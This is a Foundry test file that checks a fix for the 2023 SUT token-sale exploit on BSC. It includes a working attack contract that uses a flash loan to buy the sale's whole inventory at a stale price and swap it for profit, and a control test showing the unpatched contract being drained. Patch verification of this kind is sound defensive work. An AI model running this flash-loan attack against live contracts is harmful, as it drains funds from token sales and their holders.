// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the SUT token sale (BSC, July 2023).
//
// The fix (patch/fix.diff): SUTTokenSale.buyTokens() charges `_numberOfTokens * tokenPrice / 1e18`
// (no flooring to whole tokens) and requires `tokenPrice >= marketPrice()`, the SUT/WBNB
// PancakeSwap V3 pool's spot price, reverting with "price below market". The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/SUTTokenSale.sol) compiled with the
// on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-07-SUT_exp --match-path test/SUT_patch.sol -vv

interface ISUTSaleFull {
    function tokenPrice() external view returns (uint256);
    function tokensSold() external view returns (uint256);
    function buyTokens(uint256 _numberOfTokens) external payable;
    function settokenPrice(uint256 _tokenPrice) external;
}

interface IPancakeV3Router {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams memory params) external payable returns (uint256 amountOut);
}

interface IPoolSlot0 {
    function slot0()
        external
        view
        returns (uint160 sqrtPriceX96, int24, uint16, uint16, uint16, uint32, bool);
    function token0() external view returns (address);
    function token1() external view returns (address);
}

IWBNB constant WBNB_T = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
IERC20 constant SUT_T = IERC20(0x70E1bc7E53EAa96B74Fad1696C29459829509bE2);
IPancakeV3Router constant ROUTER_T = IPancakeV3Router(0x13f4EA83D0bd40E75C8222255bc855a974568Dd4);
IDPPOracle constant DPP_T = IDPPOracle(0xFeAFe253802b77456B4627F8c2306a9CeBb5d681);
ISUTSaleFull constant SALE_T = ISUTSaleFull(0xF075c5C7BA59208c0B9c41afcCd1f60da9EC9c37);
IPoolSlot0 constant POOL_T = IPoolSlot0(0xEBc4B13F574AE8eb68E61B3B21F3457AB2f1F2e4);

/// The DeFiHackLabs attack from test/SUT_exp.sol (testExploit + DPPFlashLoanCall + SUTToWBNB),
/// moved into its own contract so it can run against both versions. Profit stays in this contract.
contract SUTPatchAttacker {
    function run() external {
        DPP_T.flashLoan(10e18, 0, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256 baseAmount, uint256, bytes calldata) external {
        SUT_T.approve(address(ROUTER_T), type(uint256).max);
        WBNB_T.withdraw(10e18);
        SALE_T.buyTokens{value: 6.855184233076263744 ether}(SUT_T.balanceOf(address(SALE_T)));
        IPancakeV3Router.ExactInputSingleParams memory params = IPancakeV3Router.ExactInputSingleParams({
            tokenIn: address(SUT_T),
            tokenOut: address(WBNB_T),
            fee: 2500,
            recipient: address(this),
            amountIn: SUT_T.balanceOf(address(this)),
            amountOutMinimum: 0,
            sqrtPriceLimitX96: 0
        });
        ROUTER_T.exactInputSingle(params);
        WBNB_T.deposit{value: address(this).balance}();
        WBNB_T.transfer(address(DPP_T), baseAmount);
    }

    receive() external payable {}
}

contract SUTPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xf075c5c7ba59208c0b9c41afccd1f60da9ec9c37.hex";
    bytes32 constant SALT = keccak256("SUT_patch");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 30_165_901);
        vm.label(address(SALE_T), "SUTTokenSale");
        vm.label(address(SUT_T), "SUT");
        vm.label(address(WBNB_T), "WBNB");
        vm.label(address(POOL_T), "SUT/WBNB V3 pool");
        vm.label(address(DPP_T), "DPPOracle");
    }

    function _applyPatch() internal {
        vm.etch(address(SALE_T), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Spot price of one whole SUT in wei of WBNB (token0 = SUT, token1 = WBNB, both 18 decimals).
    function _spotPrice() internal view returns (uint256) {
        (uint160 sqrtPriceX96,,,,,,) = POOL_T.slot0();
        uint256 p = sqrtPriceX96;
        return (((p * p) >> 96) * 1e18) >> 96;
    }

    function _admin() internal view returns (address) {
        // SUTTokenSale slot 0: `address payable admin`
        return address(uint160(uint256(vm.load(address(SALE_T), bytes32(0)))));
    }

    /// Control: the unpatched sale sells its whole inventory at the stale price and the attacker profits.
    function test_vulnerable_exploitProfits() public {
        uint256 saleSutBefore = SUT_T.balanceOf(address(SALE_T));
        SUTPatchAttacker attacker = new SUTPatchAttacker{salt: SALT}();
        attacker.run();
        uint256 profit = WBNB_T.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: sale tokenPrice (BNB/SUT)", SALE_T.tokenPrice(), 18);
        emit log_named_decimal_uint("vulnerable: SUT sold by the sale", saleSutBefore - SUT_T.balanceOf(address(SALE_T)), 18);
        emit log_named_decimal_uint("vulnerable: attacker WBNB profit", profit, 18);
        assertEq(SUT_T.balanceOf(address(SALE_T)), 0, "inventory drained");
        assertGt(profit, 32 ether, "vulnerable sale should be exploitable");
    }

    /// The patched sale: the same attack reverts at buyTokens() and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        assertEq(POOL_T.token0(), address(SUT_T), "pool token0 is SUT");
        assertEq(POOL_T.token1(), address(WBNB_T), "pool token1 is WBNB");
        uint256 spot = _spotPrice();
        emit log_named_decimal_uint("patched: pool spot price (WBNB/SUT)", spot, 18);
        emit log_named_decimal_uint("patched: sale tokenPrice (BNB/SUT)", SALE_T.tokenPrice(), 18);
        assertLt(SALE_T.tokenPrice(), spot, "stale sale price is below the market");

        uint256 saleSutBefore = SUT_T.balanceOf(address(SALE_T));
        uint256 saleBnbBefore = address(SALE_T).balance;
        uint256 poolWbnbBefore = WBNB_T.balanceOf(address(POOL_T));
        uint256 dppWbnbBefore = WBNB_T.balanceOf(address(DPP_T));

        SUTPatchAttacker attacker = new SUTPatchAttacker{salt: SALT}();
        vm.expectRevert(bytes("price below market"));
        attacker.run();

        emit log_named_decimal_uint("patched: sale SUT kept", SUT_T.balanceOf(address(SALE_T)), 18);
        emit log_named_decimal_uint("patched: attacker WBNB", WBNB_T.balanceOf(address(attacker)), 18);
        assertEq(SUT_T.balanceOf(address(SALE_T)), saleSutBefore, "sale inventory intact");
        assertEq(address(SALE_T).balance, saleBnbBefore, "sale BNB unchanged");
        assertEq(WBNB_T.balanceOf(address(POOL_T)), poolWbnbBefore, "pool WBNB unchanged");
        assertEq(WBNB_T.balanceOf(address(DPP_T)), dppWbnbBefore, "flash-loan pool unchanged");
        assertEq(WBNB_T.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(SUT_T.balanceOf(address(attacker)), 0, "attacker holds no SUT");
    }

    /// The patched sale still sells at a price at or above the market, and charges fractional tokens.
    function test_patched_buyAtMarketPriceChargesFractionalTokens() public {
        _applyPatch();
        uint256 price = (_spotPrice() * 11) / 10; // admin re-prices the sale 10% above the pool
        vm.prank(_admin());
        SALE_T.settokenPrice(price);
        assertEq(SALE_T.tokenPrice(), price);

        address alice = makeAddr("alice");
        uint256 amount = 1.5 ether; // 1.5 SUT
        uint256 cost = (amount * price) / 1e18;
        vm.deal(alice, 10 ether);

        // Underpaying by 1 wei is refused: the fractional half token is charged now.
        vm.prank(alice);
        vm.expectRevert();
        SALE_T.buyTokens{value: cost - 1}(amount);

        uint256 soldBefore = SALE_T.tokensSold();
        uint256 saleBnbBefore = address(SALE_T).balance;
        vm.prank(alice);
        SALE_T.buyTokens{value: cost}(amount);
        assertEq(SUT_T.balanceOf(alice), amount, "alice receives 1.5 SUT");
        assertEq(address(SALE_T).balance, saleBnbBefore + cost, "sale receives the full price");
        assertEq(SALE_T.tokensSold(), soldBefore + amount, "tokensSold updated");
        emit log_named_decimal_uint("patched: sale price set (BNB/SUT)", price, 18);
        emit log_named_decimal_uint("patched: alice paid for 1.5 SUT (BNB)", cost, 18);

        // A sub-token buy is no longer free.
        address bob = makeAddr("bob");
        vm.prank(bob);
        vm.expectRevert();
        SALE_T.buyTokens{value: 0}(0.9 ether);
    }
}
